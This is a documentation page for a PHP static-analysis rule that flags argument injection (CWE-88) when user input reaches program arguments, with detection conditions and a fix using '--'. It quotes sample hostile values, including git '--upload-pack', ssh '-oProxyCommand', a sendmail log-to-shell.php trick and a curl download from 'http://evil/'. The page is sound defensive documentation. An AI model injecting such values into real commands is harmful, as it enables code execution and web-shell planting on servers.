---
title: TaintedCommandArgument
code: MIR0824
description: "User input becomes an argument of a program run without a shell and can pass it an option."
sidebar:
  hidden: true
  order: 824
---

Passing the command as an array to `proc_open()` or Symfony's `new Process()` avoids the shell, so the input can't inject shell syntax. The program still parses its arguments, though, and a value such as `--upload-pack=touch /tmp/pwned` for `git clone` or `-oProxyCommand=...` for `ssh` runs code (CWE-88). Reported for a tainted array element after the program name, unless a `--` element comes before it, the element starts with a literal (`'--branch=' . $b`), or the value was checked not to start with `-`: `str_starts_with($x, '-')`, `$x[0] === '-'`, `strpos($x, '-') === 0` or `substr($x, 0, 1) === '-'` failing, or `str_starts_with($x, 'https://')` holding.

The same goes for a shell command: `escapeshellarg()` keeps the value one word, but a word starting with `-` is still an option (`'sendmail -t ' . escapeshellarg($to)` with `-X/var/www/shell.php`). Reported for an `escapeshellarg()` of tainted data that starts a word after the program name in `system()`, `exec()`, `shell_exec()`, `passthru()`, `popen()`, `proc_open()`, a backtick command or `Process::fromShellCommandline()`, unless a `--` word comes before it or the value was checked not to start with `-`.

`escapeshellcmd()` escapes shell metacharacters but doesn't quote, so request data inside it can still add arguments (`'curl ' . $url` with `-o /var/www/x.php http://evil/`). That is reported here too; request data starting the command picks the program and reports `TaintedShell`.

## Example

```php
<?php
proc_open(['git', 'clone', $_GET['repo']], $spec, $pipes); // TaintedCommandArgument
```

## How to fix

Put `--` before user-supplied arguments (`['git', 'clone', '--', $repo]`), or reject values that start with `-`.
